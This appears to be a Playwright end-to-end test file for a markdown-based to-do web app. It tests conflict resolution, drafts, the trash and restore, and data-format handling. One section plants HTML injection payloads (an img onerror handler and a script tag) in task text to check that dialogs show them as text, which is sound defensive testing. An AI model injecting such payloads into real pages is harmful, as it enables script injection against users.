    check("…then the title, then the notes ('changed' + line counts + preview)", "Title" in rows_.nth(1).inner_text() and "Mine title" in rows_.nth(1).inner_text()
          and "Notes" in rows_.nth(2).inner_text() and "changed" in rows_.nth(2).inner_text() and "line TWO from elsewhere" in rows_.nth(2).inner_text(), rows_.nth(2).inner_text())
    src = page.inner_text("#modal .cf-src")
    check("…which is newer, when theirs was saved and by whom", "Theirs:" in src and "by Other device" in src and "Yours:" in src and "newer" in src, src)
    fits = page.evaluate("() => { const m = document.querySelector('#modal'), r = m.getBoundingClientRect(); return r.right <= innerWidth + 1 && m.scrollWidth <= m.clientWidth + 1; }")
    check("…usable on a 338 px phone (no sideways overflow)", fits)
    check("…the three choices are unchanged", page.locator("#modal .btns button").count() == 3)
    page.screenshot(path=str(SHOTS / "45-phone-338-conflict-diff.png"))
    page.click("#modal [data-a=reload]"); page.wait_for_timeout(700)
    tr = fg.trash(); mds = [v for k, v in tr.items() if k.endswith(".md")]; js = [json.loads(v) for k, v in tr.items() if k.endswith(".json")]
    check("Overwritten B: 'Use their version' keeps YOUR version in the trash (replaced, this device)", len(mds) == 1 and "Mine title" in mds[0] and js[0]["reason"] == "replaced" and js[0]["by"] == "this device"
          and "line TWO from elsewhere" in fg.files()["cf.md"], (list(tr), js))
    page.fill("#f-title", "Mine again")
    fg.ext_edit("cf.md", fm("t-cf", "Theirs three", f"due: {D(7)}\n") + "\nline one\n")
    page.wait_for_selector("#d-banner.on", timeout=4000)
    theirs = fg.files()["cf.md"]
    page.click("#d-save"); page.wait_for_selector("#modal [data-a=over]"); page.click("#modal [data-a=over]"); page.wait_for_timeout(800)
    tr = fg.trash(); mds = [v for k, v in tr.items() if k.endswith(".md")]; js = [json.loads(v) for k, v in tr.items() if k.endswith(".json")]
    check("Overwritten B: 'Overwrite with mine' keeps THEIR text in the trash first (replaced, elsewhere)", theirs in mds and any(j["by"] == "elsewhere" and j["reason"] == "replaced" for j in js)
          and "Mine again" in fg.files()["cf.md"], (len(mds), [j["by"] for j in js]))
    page.click("#d-close"); page.wait_for_timeout(200)
    recently_deleted(page)
    txt = page.inner_text("#modal")
    check("…both replaced versions are in Recently deleted, labelled and restorable", page.locator("#modal .rd-item").count() == 2 and "Replaced: your version" in txt and "Replaced: the other version" in txt
          and page.locator("#modal .rd-item button", has_text="Restore").count() == 2, txt[:300])
    page.click("#modal [data-a=close]")
    row(page, "Mine again").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Edit of a file deleted elsewhere")
    fg.ext_delete("cf.md")
    page.wait_for_selector("#d-banner.on", timeout=4000)
    page.click("#d-save"); page.wait_for_selector("#modal .cf-diff")
    check("Overwritten A: if theirs was deleted, the dialog says so", "the file was deleted" in page.inner_text("#modal .cf-diff"))
    page.click("#modal [data-a=reload]"); page.wait_for_timeout(700)
    check("…'Use their version' accepts the delete but keeps your edit in the trash", "cf.md" not in fg.files() and any("Edit of a file deleted elsewhere" in v for v in fg.trash().values())
          and not page.locator("#drawer.open").count())
    check("C (conflicts): never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("C (conflicts): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- E. Overwritten C: drafts saved on the device, offered after a restart ----------
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Inbox"}))
    page.goto(APP); page.wait_for_selector(".row")
    key = "todo.autodraft|demo|t-s01"
    draft = lambda: page.evaluate("k => localStorage.getItem(k)", key)
    row(page, "Call insurance agent").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Draft title X")
    page.wait_for_timeout(600)
    check("Overwritten C: no draft before the ~2 s pause", draft() is None)
    page.wait_for_timeout(1900)
    d = json.loads(draft() or "{}")
    check("…then the unsaved edit is saved on the device, keyed by scope and task id", d.get("id") == "t-s01" and d.get("fields", {}).get("title") == "Draft title X"
          and d.get("due") == D(1) and d.get("version") and d.get("file") == "call-insurance-agent.md" and "body" in d and d.get("savedAt"), d)
    page.evaluate("() => { __todo.S.redirecting = true; }")       # skip the browser's leave-page prompt for the test
    page.reload(); page.wait_for_selector("#modal [data-a=restore]")
    txt = page.inner_text("#modal")
    check("…on the next start: 'You had unsaved changes to <title> (due <date>)' — Restore / Discard", "You had unsaved changes to Draft title X" in txt and "(due " in txt
          and page.locator("#modal [data-a=discard]").count() == 1, txt)
    page.screenshot(path=str(SHOTS / "46-phone-draft-offer.png"))
    page.click("#modal [data-a=restore]"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("…Restore opens the editor with the draft applied and dirty (same version: no banner)", page.input_value("#f-title") == "Draft title X"
          and "on" in page.get_attribute("#d-dirty", "class") and page.locator("#d-banner.on").count() == 0)
    page.click("#d-save"); page.wait_for_timeout(400)
    check("…a successful save clears the draft", draft() is None and "title: Draft title X" in files_of(page)["call-insurance-agent.md"])
    page.fill("#f-title", "Will discard"); page.wait_for_timeout(2300)
    check("…(draft saved again while editing)", draft() is not None)
    page.click("#d-close"); page.click("#modal [data-a=discard]"); page.wait_for_timeout(200)
    check("…Discard clears it", draft() is None)
    row(page, "Draft title X").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(2300)
    page.click("#d-close"); page.wait_for_timeout(200)
    check("…opening and closing with no changes leaves no draft", draft() is None and not page.evaluate("() => Object.keys(localStorage).some(k => k.startsWith('todo.autodraft|'))"))
    page.click("#d-close") if page.locator("#drawer.open").count() else None
    page.fill("#qa", ""); page.evaluate("() => { const T = __todo; T.S.tasks.get('t-s02') && T.openDrawer('t-s02'); }"); page.wait_for_timeout(300)
    page.fill("#f-title", "Discard at start"); page.wait_for_timeout(2300)
    page.evaluate("() => { __todo.S.redirecting = true; }"); page.reload(); page.wait_for_selector("#modal [data-a=discard]")
    page.click("#modal [data-a=discard]"); page.wait_for_timeout(200)
    check("…Discard at start removes the draft and leaves the task alone", not page.evaluate("() => Object.keys(localStorage).some(k => k.startsWith('todo.autodraft|'))")
          and page.locator("#drawer.open").count() == 0)
    check("E1 (drafts, demo): no page errors", not errors, errors[:3])
    ctx.close()

    dfiles = {"dr1.md": fm("t-d1", "Draft one", f"due: {D(2)}\n"), "dr2.md": fm("t-d2", "Draft two"), "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox"]\n}\n'}
    fg = FakeGraph(FOLDER, dict(dfiles))
    ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    row(page, "Draft one").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Draft one — my phone edit"); page.wait_for_timeout(2300)
    fg.ext_edit("dr1.md", fm("t-d1", "Draft one changed on the PC", f"due: {D(2)}\n"))
    page.evaluate("() => { __todo.S.redirecting = true; }"); page.reload(); page.wait_for_selector("#modal [data-a=restore]"); page.wait_for_function(ready)
    page.click("#modal [data-a=restore]"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    check("Overwritten C: a draft for a file changed since opens with the 'changed elsewhere' banner", page.locator("#d-banner.on").count() == 1 and page.input_value("#f-title") == "Draft one — my phone edit")
    page.click("#d-save"); page.wait_for_selector("#modal .cf-diff")
    check("…and Save asks (conflict dialog with the diff), never overwrites silently", "Changed elsewhere" in page.inner_text("#modal") and "changed on the PC" in fg.files()["dr1.md"])
    page.click("#modal [data-a=over]"); page.wait_for_timeout(700)
    check("…Overwrite with mine then saves the draft (their version kept in the trash)", "my phone edit" in fg.files()["dr1.md"] and any("changed on the PC" in v for v in fg.trash().values()))
    page.click("#d-close"); page.wait_for_timeout(200)
    row(page, "Draft two").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Draft two survives a delete"); page.wait_for_timeout(2300)
    fg.ext_delete("dr2.md")
    page.evaluate("() => { __todo.S.redirecting = true; }"); page.reload(); page.wait_for_selector("#modal [data-a=restore]"); page.wait_for_function(ready)
    check("Overwritten C: a draft whose task no longer exists offers 'Restore as new task'", page.inner_text("#modal [data-a=restore]") == "Restore as new task" and "no longer exists" in page.inner_text("#modal"))
    page.click("#modal [data-a=restore]"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.click("#d-saveclose"); page.wait_for_timeout(700)
    check("…which saves it as a new task file", "draft-two-survives-a-delete.md" in fg.files() and "Draft two survives a delete" in fg.files()["draft-two-survives-a-delete.md"], list(fg.top_files()))
    check("…and leaves no drafts behind", not page.evaluate("() => Object.keys(localStorage).some(k => k.startsWith('todo.autodraft|'))"))
    check("E2 (drafts, OneDrive): never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("E2 (drafts, OneDrive): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- F. hostile task text in the new dialogs (delete, check-off, conflict diff, Recently deleted, draft offer) ----------
    evil = "<img src=x onerror=\"window.__xss=(window.__xss||0)+1\">"
    q = lambda s: "'" + s.replace("'", "''") + "'"          # YAML single-quoted
    hfiles = {"ev.md": fm("t-ev", q("Evil parent " + evil), f"due: {D(3)}\n") + f"\nnote {evil}\n- [ ] {evil} line\n",
              "evs.md": fm("t-evs", q("Evil child " + evil), "parent: t-ev\n"),
              "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox"]\n}\n'}
    fg = FakeGraph(FOLDER, dict(hfiles))
    ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Inbox", "todo.pollMs": 300}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    no_markup = lambda: page.locator("#modal img").count() == 0 and not page.evaluate("window.__xss")
    delete_row(page, "Evil parent")
    check("F: the delete dialog shows hostile titles (task and subtask) as text", no_markup() and page.inner_text("#modal").count("<img") >= 2, page.inner_text("#modal")[:300])
    page.click("#modal [data-a=cancel]"); page.wait_for_timeout(200)
    row(page, "Evil parent").locator(".ck").click(); page.wait_for_selector("#modal [data-a=all]")
    page.click("#modal [data-a=all]"); page.wait_for_timeout(100)
    armed_bg = page.eval_on_selector("#modal [data-a=all]", """b => { const d = document.createElement('i'); d.style.color = 'var(--danger)'; b.after(d);
        const red = getComputedStyle(d).color; d.remove(); return [getComputedStyle(b).backgroundColor, red, b.classList.contains('primary')]; }""")
    check("Checked off D: the armed Check all stays the highlighted button (not recoloured red)", armed_bg[0] != armed_bg[1] and armed_bg[2], armed_bg)
    check("F: the check-off dialog (armed) shows a hostile title as text", no_markup() and "<img" in page.inner_text("#modal"), page.inner_text("#modal")[:200])
    page.click("#modal [data-a=cancel]"); page.wait_for_timeout(200)
    row(page, "Evil parent").locator(".ttl").click(); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Mine " + evil)
    fg.ext_edit("ev.md", fm("t-ev", q("Theirs " + evil), f"due: {q(evil)}\n") + f"\ntheirs {evil}\n<script>window.__xss=100</script>\n")
    page.wait_for_selector("#d-banner.on", timeout=4000)
    page.click("#d-save"); page.wait_for_selector("#modal .cf-diff")
    check("F: the conflict comparison shows hostile titles, due and notes as text", no_markup() and page.locator("#modal script").count() == 0
          and "<img" in page.inner_text("#modal .cf-diff"), page.inner_text("#modal .cf-diff")[:300])
    page.click("#modal [data-a=reload]"); page.wait_for_timeout(700)
    if page.locator("#drawer.open").count(): page.click("#d-close")
    page.wait_for_timeout(200)
    recently_deleted(page)
    check("F: Recently deleted shows a replaced hostile version as text", page.locator("#modal .rd-item").count() >= 1 and no_markup() and "<img" in page.inner_text("#modal"), page.inner_text("#modal")[:300])
    page.click("#modal [data-a=close]"); page.wait_for_timeout(200)
    page.evaluate("() => __todo.openDrawer('t-evs')"); page.wait_for_selector("#drawer.open"); page.wait_for_timeout(300)
    page.fill("#f-title", "Draft " + evil); page.wait_for_timeout(2300)
    page.evaluate("() => { __todo.S.redirecting = true; }"); page.reload(); page.wait_for_selector("#modal [data-a=restore]"); page.wait_for_function(ready)
    check("F: the unsaved-changes offer shows a hostile title as text", no_markup() and "<img" in page.inner_text("#modal"), page.inner_text("#modal")[:200])
    page.click("#modal [data-a=discard]"); page.wait_for_timeout(200)
    check("F: no hostile markup ran anywhere (rows, editor, dialogs)", not page.evaluate("window.__xss") and page.locator("#rows img").count() == 0)
    check("F (hostile text): never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("F (hostile text): no page errors", not errors, errors[:3])
    ctx.close()

    # ---------- G. Restore follow-up (2026-11-07): a task with 7 levels of subtasks, parents in the trash, partial restore, Undo ----------
    names = ["A-top", "B-two", "C-three", "D-four", "E-five", "F-six", "G-seven"]
    ids = [f"t-g{i}" for i in range(7)]
    gfiles = {}
    for i, n in enumerate(names):
        title = q(n + " " + evil) if n == "F-six" else n
        extra = (f"due: {D(2)}\n" if i == 0 else f"parent: {ids[i-1]}\n") + ("" if i else "")
        gfiles[f"{n.lower()}.md"] = fm(ids[i], title, extra) + f"\nnotes of {n}\n"
    gfiles["s-sib.md"] = fm("t-gs", "S-sib", "parent: t-g0\n") + "\nsibling notes\n"
    gfiles["_todo.json"] = '{\n  "format": 3,\n  "lists": ["Inbox"]\n}\n'
    tasks8 = [k for k in gfiles if k.endswith(".md")]
    fg = FakeGraph(FOLDER, dict(gfiles)); gfiles = dict(fg.files())          # the fixture as stored (folder layout)
    ctx, page, errors = new_page(browser, phone=True, init=od_init(**{"todo.list": "Inbox"}))
    fg.install(page)
    page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    page.evaluate("""() => { const s = __todo.S.store, c = s.create.bind(s); window.__creates = [];
        s.create = async (p, t) => { if (window.__failAfter != null && !p.startsWith('.trash') && window.__failAfter-- <= 0) throw new Error('test: connection lost');
          const v = await c(p, t); if (!p.startsWith('.trash')) window.__creates.push(p); return v; }; }""")
    rd_item = lambda title: page.locator("#modal .rd-item", has=page.locator(".rd-ttl", has_text=title))
    def restore(title):
        rd_item(title).locator("button", has_text="Restore").click(); page.wait_for_timeout(300)
    def settle():
        page.wait_for_function("() => !document.querySelector('#rd-list')?.textContent.includes('Restoring') && !document.querySelector('#rd-list')?.textContent.includes('Loading')", timeout=15000)
    order_ok = lambda seq: all(seq.index(f"{a.lower()}.md") < seq.index(f"{b.lower()}.md") for a, b in zip(names, names[1:]) if f"{a.lower()}.md" in seq and f"{b.lower()}.md" in seq)

    delete_row(page, "A-top")
    check("G: the delete dialog lists all 7 subtasks (every level)", "Also delete its 7 subtasks" in page.inner_text("#modal"), page.inner_text("#modal")[:300])
    page.click("#modal [data-a=ok]"); page.wait_for_timeout(1500)
    check("G: …all 8 files are in the trash", not any(k in fg.files() for k in tasks8) and len([k for k in fg.trash() if k.endswith(".md")]) == 8, list(fg.top_files()))
    for k, v in list(fg.trash().items()):                    # sidecars from before this build have no parent: the app reads it from the file
        if k.endswith(".json"):
            j = json.loads(v); j.pop("parent", None); fg.ext_edit(k, json.dumps(j, indent=2) + "\n")
    recently_deleted(page)
    check("G: '+ 7 subtasks' on the top task's entry, '+ 3 subtasks' on D-four's (even without parent in the sidecars)",
          "+ 7 subtasks" in rd_item("A-top").inner_text() and "+ 3 subtasks" in rd_item("D-four").inner_text() and "subtask" not in rd_item("G-seven").inner_text(),
          (rd_item("A-top").inner_text(), rd_item("D-four").inner_text()))
    restore("A-top"); page.wait_for_selector("#modal [data-a=all]")
    txt = page.inner_text("#modal")
    lis = page.locator("#modal .dl-subs li")
    check("G: Restore asks about all 7 subtasks across 7 levels, indented by level", "and its 7 subtasks (7 levels)?" in txt and lis.count() == 7
          and page.evaluate("() => [...document.querySelectorAll('#modal .dl-subs li')].map(l => parseInt(l.style.marginLeft)).sort((a,b) => a-b).pop()") == 70, txt[:400])
    shown = [l.split(" ")[0] for l in page.evaluate("() => [...document.querySelectorAll('#modal .dl-subs li')].map(l => l.textContent)")]
    check("G: …shown as a tree: each task followed by its own subtasks", shown in (["B-two", "C-three", "D-four", "E-five", "F-six", "G-seven", "S-sib"], ["S-sib", "B-two", "C-three", "D-four", "E-five", "F-six", "G-seven"]), shown)
    check("G: hostile titles in the restore dialog stay text", page.locator("#modal img").count() == 0 and "<img" in txt and not page.evaluate("window.__xss"))
    page.screenshot(path=str(SHOTS / "47-phone-restore-tree.png"))
    page.evaluate("() => { window.__creates = []; }")
    page.click("#modal [data-a=all]"); settle(); page.wait_for_timeout(300)
    seq = page.evaluate("window.__creates")
    check("G: Restore all brings back all 8 files with their exact text; the trash is empty",
          all(fg.files().get(k) == gfiles[k] for k in tasks8) and not fg.trash(), [k for k in tasks8 if fg.files().get(k) != gfiles[k]])
    check("G: …top level first: every parent comes back before its subtasks", len(seq) == 8 and order_ok(seq) and seq[0] == "a-top.md", seq)
    check("G: …says how many were restored", "Restored 8 tasks" in page.inner_text("#toast"), page.inner_text("#toast"))
    page.click("#modal [data-a=close]"); page.wait_for_timeout(200)
    check("G: …the tree is back in the list", row(page, "A-top").count() == 1 and page.evaluate("() => __todo.all().length") == 8)
    page.click("#undo-btn"); page.wait_for_timeout(2500)
    check("G: one Undo deletes the whole restore again (back to the trash)", not any(k in fg.files() for k in tasks8) and len([k for k in fg.trash() if k.endswith(".md")]) == 8,
          [k for k in tasks8 if k in fg.files()])

    # Q2: restoring a subtask alone while its parents are in the trash
    recently_deleted(page); restore("D-four"); page.wait_for_selector("#modal [data-a=up]")
    txt = page.inner_text("#modal")
    check("G: a subtask whose parent is in the trash asks 'Its parent … is also in Recently deleted — restore them too?'",
          "Its parent C-three is also in Recently deleted (and 2 tasks above it)" in txt and page.locator("#modal [data-a=only]").count() == 1, txt)
    page.evaluate("() => { window.__creates = []; }")
    page.click("#modal [data-a=up]"); page.wait_for_selector("#modal [data-a=all]")
    check("G: …then asks about its own 3 subtasks", "D-four and its 3 subtasks" in page.inner_text("#modal"), page.inner_text("#modal")[:200])
    page.click("#modal [data-a=all]"); settle(); page.wait_for_timeout(300)
    seq = page.evaluate("window.__creates")
    check("G: …parents and subtasks back (7), top first; the sibling stays in the trash", len(seq) == 7 and order_ok(seq) and seq[0] == "a-top.md"
          and "s-sib.md" not in fg.files() and len([k for k in fg.trash() if k.endswith(".md")]) == 1, seq)
    restore("S-sib"); settle()
    check("G: …the sibling, its parent back, restores without any question", "s-sib.md" in fg.files() and not fg.trash())
    page.click("#modal [data-a=close]"); page.wait_for_timeout(200)

    # a connection lost half way: what's back stays back; the rest finishes from the highest remaining entry
    delete_row(page, "A-top"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(1500)
    recently_deleted(page); restore("A-top"); page.wait_for_selector("#modal [data-a=all]")
    page.evaluate("() => { window.__failAfter = 3; }")
    page.click("#modal [data-a=all]"); settle(); page.wait_for_timeout(300)
    page.evaluate("() => { window.__failAfter = null; }")
    back = [k for k in tasks8 if k in fg.files()]
    check("G: connection lost after 3: 'Restored 3 of 8 — 5 are still in Recently deleted.'", "Restored 3 of 8 — 5 are still in Recently deleted." in page.inner_text("#toast")
          and len(back) == 3 and page.locator("#modal .rd-item").count() == 5, (page.inner_text("#toast"), back))
    rest = [n for n in names if f"{n.lower()}.md" not in back]
    restore(rest[0])
    if page.locator("#modal [data-a=all]").count(): page.click("#modal [data-a=all]")
    settle(); page.wait_for_timeout(300)
    check("G: …one more Restore (with its subtasks) on the highest remaining entry finishes the job", all(fg.files().get(k) == gfiles[k] for k in tasks8) and not fg.trash(),
          [k for k in tasks8 if fg.files().get(k) != gfiles[k]])
    page.click("#modal [data-a=close]"); page.wait_for_timeout(200)

    # decision 1: a subtask deleted separately earlier is included, and marked
    page.evaluate("() => __todo.removeTask(__todo.S.tasks.get('t-g6'))"); page.wait_for_timeout(800)
    for k, v in list(fg.trash().items()):
        if k.endswith(".json"):
            j = json.loads(v); j["deletedAt"] = "2026-01-01T00:00:00.000Z"; fg.ext_edit(k, json.dumps(j, indent=2) + "\n")
    page.evaluate("() => __todo.render()"); page.wait_for_timeout(200)
    page.evaluate("async () => { await __todo.removeTask(__todo.S.tasks.get('t-g5')); await __todo.removeTask(__todo.S.tasks.get('t-g4')); __todo.render(); }"); page.wait_for_timeout(800)
    recently_deleted(page); restore("E-five"); page.wait_for_selector("#modal [data-a=only]")
    lis = page.locator("#modal .dl-subs li")
    check("G (decision 1): a subtask deleted separately earlier is in the list, marked 'deleted separately'", lis.count() == 2
          and "deleted separately" in lis.nth(1).inner_text() and "G-seven" in lis.nth(1).inner_text() and "deleted separately" not in lis.nth(0).inner_text(), [lis.nth(i).inner_text() for i in range(lis.count())])
    page.click("#modal [data-a=only]"); settle()
    check("G: 'Only this task' restores just that one", "e-five.md" in fg.files() and "f-six.md" not in fg.files() and "g-seven.md" not in fg.files())
    restore("F-six"); page.wait_for_selector("#modal [data-a=all]"); page.click("#modal [data-a=all]"); settle()
    check("G: …and the rest come back from the next level", all(fg.files().get(k) == gfiles[k] for k in tasks8) and not fg.trash())
    page.click("#modal [data-a=close]")
    check("G: no hostile markup ran", not page.evaluate("window.__xss"))
    check("G (restore tree, OneDrive): never wrote without If-Match", not fg.violations, fg.violations[:3])
    check("G (restore tree, OneDrive): no page errors", not [e for e in errors if "test: connection lost" not in e], errors[:3])
    ctx.close()

def test_format_check(browser):
    print("\n[24] Data-format check: a newer folder, or an old flat one, opens read-only (R2-5 step 0, decision 14)")
    fm = lambda i, title: f"---\nid: {i}\ntitle: {title}\nstatus: open\norder: 1\n---\n- [ ] a line\n"
    cfg = lambda f: '{\n  "format": %d,\n  "folders": []\n}\n' % f
    od_init = lambda **kv: TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.folder": FOLDER, "todo.pollMs": 300, "todo.everSignedIn": True, "todo.list": "", **kv})
    ready = "__todo.S.store && __todo.S.store.ready === true"
    # format 4 (and 5, R2-22; 6, R3-1): normal
    fg = FakeGraph(FOLDER, {"a.md": fm("t-a", "Alpha"), "_todo.json": cfg(4)})
    ctx, page, errors = new_page(browser, phone=True, init=od_init())
    fg.install(page); page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    check("format 4 folder: no read-only bar, quick-add on", not page.is_visible("#ro-bar") and page.is_enabled("#qa"))
    # another device's newer build updates the folder mid-session → read-only from the next check
    fg.ext_edit("_todo.json", cfg(6)); page.wait_for_timeout(1200)
    check("…the folder becomes format 6 elsewhere (reminder kinds, R3-1): still normal", not page.is_visible("#ro-bar") and page.is_enabled("#qa"))
    fg.ext_edit("_todo.json", cfg(7)); page.wait_for_selector("#ro-bar:not([hidden])", timeout=5000)
    check("…the folder becomes format 7 elsewhere: the read-only bar appears on the next check", "data format 7" in page.inner_text("#ro-text") and page.is_disabled("#qa"), page.inner_text("#ro-text"))
    before = fg.files()["a.md"]
    row(page, "Alpha").locator(".ck").click(); page.wait_for_timeout(600)
    if page.locator("#modal [data-a=one]").count(): page.click("#modal [data-a=one]"); page.wait_for_timeout(600)
    check("…a check-off is refused and undone on screen; the file is unchanged", fg.files()["a.md"] == before and page.evaluate("__todo.all().find(t => t.id === 't-a').status") == "open"
          and "Read-only" in page.inner_text("#toast"), page.inner_text("#toast"))
    row(page, "Alpha").locator(".row-more").click(); page.locator("#pop button", has_text="Delete").click(); page.click("#modal [data-a=ok]"); page.wait_for_timeout(600)
    check("…a delete is refused too: the file stays, nothing written to .trash", "a.md" in fg.files() and not fg.trash())
    r = page.evaluate("async () => { __todo.S.lists.push('Sneaky'); try { await __todo.saveConfig(); return 'saved'; } catch (e) { return e.constructor.name; } }"); page.wait_for_timeout(300)
    check("…and _todo.json is never rewritten with the older format (the write is refused)", '"format": 7' in fg.files()["_todo.json"] and "Sneaky" not in fg.files()["_todo.json"], (r, fg.files()["_todo.json"]))
    r = page.evaluate("async () => { try { await __todo.S.store.createFolder('Sneaky'); return 'made'; } catch (e) { return e.constructor.name; } }")
    check("…folder changes are refused too (create folder)", r == "ReadOnlyError" and "Sneaky" not in fg.folders(), r)
    check("format check (OneDrive): never wrote without If-Match", not fg.violations, fg.violations[:3])
    ctx.close()
    # opened fresh on a format-7 folder (the device copy is per context, so this is a cold start)
    fg = FakeGraph(FOLDER, {"a.md": fm("t-a", "Alpha"), "_todo.json": cfg(7)})
    ctx, page, errors2 = new_page(browser, phone=False, init=od_init())
    fg.install(page); page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    check("opening a format-7 folder: read-only bar with a Reload button, tasks still shown", page.is_visible("#ro-bar") and page.is_visible("#ro-reload") and row(page, "Alpha").count() == 1)
    check("…quick-add is off", page.is_disabled("#qa"))
    check("…the Diagnostics log says why", "read-only" in page.evaluate("localStorage.getItem('todo.deviceLog') || ''"))
    ctx.close()
    # R2-5 decision 14: an old flat folder (format 3, list: lines) opens read-only until Claude converts it
    old = {"b.md": "---\nid: t-b\ntitle: Beta\nstatus: open\nlist: Home\norder: 1\n---\n", "_todo.json": '{\n  "format": 3,\n  "lists": ["Inbox", "Home"]\n}\n'}
    fg = FakeGraph(FOLDER, old, raw=True)
    ctx, page, errors3 = new_page(browser, phone=True, init=od_init())
    fg.install(page); page.goto(APP); page.wait_for_selector(".row"); page.wait_for_function(ready)
    check("old flat folder (format 3): read-only bar says it needs converting, no Reload button", page.is_visible("#ro-bar") and "old list layout" in page.inner_text("#ro-text")
          and not page.is_visible("#ro-reload") and page.is_disabled("#qa"), page.inner_text("#ro-text"))
    before = fg.files()["b.md"]
    row(page, "Beta").locator(".ck").click(); page.wait_for_timeout(600)
    check("…its tasks show (in / (root)) but nothing is written", row(page, "Beta").count() == 1 and fg.files()["b.md"] == before and not fg.violations)
    check("format check: no page errors", not errors and not errors2 and not errors3, (errors + errors2 + errors3)[:3])
    ctx.close()


def test_r25_folders(browser):
    print("\n[25] R2-5: the folder is the list (data format 4)")
    D = lambda n: (datetime.date.today() + datetime.timedelta(days=n)).isoformat()
    files_of = lambda page: Files(page.evaluate("() => Object.fromEntries([...__todo.S.store.files].map(([k, v]) => [k, v.text]))"))
    picks = lambda page: [x.strip() for x in page.locator("#modal .pick .go").all_inner_texts()]
    def open_picker(page):
        page.click("#list-name"); page.wait_for_selector("#modal .pick")
    def go_folder(page, name):
        open_picker(page); page.locator("#modal .pick .go", has_text=name).first.click(); page.wait_for_timeout(200)
    def menu(page, title, label):
        row(page, title).locator(".row-more").click(); page.locator("#pop button", has_text=label).click()

    # ---------- A. demo store (MemStore), phone ----------
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP); page.wait_for_selector(".row")
    check("the header names the folder", page.inner_text("#list-label") == "Home")
    check("demo data is in the folder layout: no list: lines, _todo.json format 4 with folders",
          not any("\nlist:" in v for k, v in files_of(page).items() if k.endswith(".md")) and json.loads(files_of(page)["_todo.json"]) == {"format": 4, "folders": ["Home", "Rental", "School"]})
    open_picker(page)
    p0 = picks(page)
    check("the picker is 'Folders': / (root) first, then the folders in their order, then Today", page.inner_text("#modal h3") == "Folders" and p0[:4] == ["/ (root)", "Home", "Rental", "School"] and "Today (all folders)" in p0[4], p0)
    check("/ (root) can't be renamed or deleted (no ✎)", page.locator("#modal .pick").first.locator("button.ren").count() == 0)
    page.click("#modal [data-a=new]"); page.wait_for_selector("#m-name")
    errs = {}
    for bad in ["a/b", "back\\slash", ".hidden", "_sys", "trail.", "con", "HOME", ""]:
        page.fill("#m-name", bad); page.click("#modal [data-a=ok]"); page.wait_for_timeout(80); errs[bad] = page.inner_text("#m-err")
    check("folder-name rules: no / or \\, no leading . or _, no trailing dot, no Windows reserved names, unique ignoring case", all(errs.values()) and page.locator("#m-name").count() == 1, errs)
    page.fill("#m-name", "Errands"); page.click("#modal [data-a=ok]"); page.wait_for_timeout(300)
    cfg = json.loads(files_of(page)["_todo.json"])
    check("New folder: made in the store, added to _todo.json's folders, and opened", page.inner_text("#list-label") == "Errands"
          and "Errands" in page.evaluate("__todo.S.store.folders()") and cfg.get("folders") == ["Home", "Rental", "School", "Errands"] and cfg.get("format") == 4, cfg)
    check("…an empty folder says so", "No open tasks in “Errands”" in page.inner_text("#rows"))
    page.fill("#qa", "Buy stamps"); page.press("#qa", "Enter"); page.wait_for_timeout(300)
    check("quick-add in a folder saves the file in that folder", "Errands/buy-stamps.md" in dict(files_of(page)) and "\nlist:" not in files_of(page)["Errands/buy-stamps.md"])

    go_folder(page, "Home")
    fam = ["solar-panel-cleaning.md", "get-quotes.md", "compare-inverter-readings.md", "export-readings-csv.md"]
    before = {n: files_of(page)["Home/" + n] for n in fam}
    menu(page, "Solar panel cleaning", "Move to folder"); page.wait_for_selector("#modal .pick")
    check("Move to folder… lists / (root) and every folder", picks(page)[:5] == ["/ (root)", "Home", "Rental", "School", "Errands"], picks(page))
    page.locator("#modal .pick .go", has_text="Errands").click(); page.wait_for_timeout(500)
    fs = dict(files_of(page))
    check("Move to folder… moves the task and its whole family (every level) into the folder", all(("Errands/" + n) in fs and ("Home/" + n) not in fs for n in fam), [k for k in fs if "solar" in k or "quotes" in k or "inverter" in k or "csv" in k])
    check("…subtask files are moved unchanged (byte for byte)", all(fs["Errands/" + n] == before[n] for n in fam[1:]))
    check("…and the family left the Home view", row(page, "Solar panel cleaning").count() == 0)
    go_folder(page, "Errands")
    row(page, "Solar panel cleaning").locator("[data-act=expand]").click(); page.wait_for_timeout(150)
    menu(page, "Get three cleaning quotes", "Move to folder"); page.locator("#modal .pick .go", has_text="Home").click(); page.wait_for_selector("#modal [data-a=ok]")
    txt = page.inner_text("#modal")
    check("a subtask alone: asks — Cancel / Make it a top-level task in Home", "A subtask stays in its parent's folder" in txt and "Make it a top-level task in Home" in txt and page.locator("#modal [data-a=cancel]").count() == 1, txt)
